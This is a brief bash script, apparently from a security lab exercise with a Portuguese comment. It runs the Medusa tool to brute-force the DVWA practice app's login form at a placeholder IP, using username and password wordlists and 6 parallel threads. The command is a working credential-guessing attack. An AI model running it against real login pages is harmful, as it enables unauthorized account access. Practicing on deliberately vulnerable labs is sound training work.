#!/bin/bash

# Comando para iniciar as tentativas de login com Medusa
medusa -h IP_MAQUINA -U users_form.txt -P  senhas_form.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m FAIL:'Login failed' -t 6
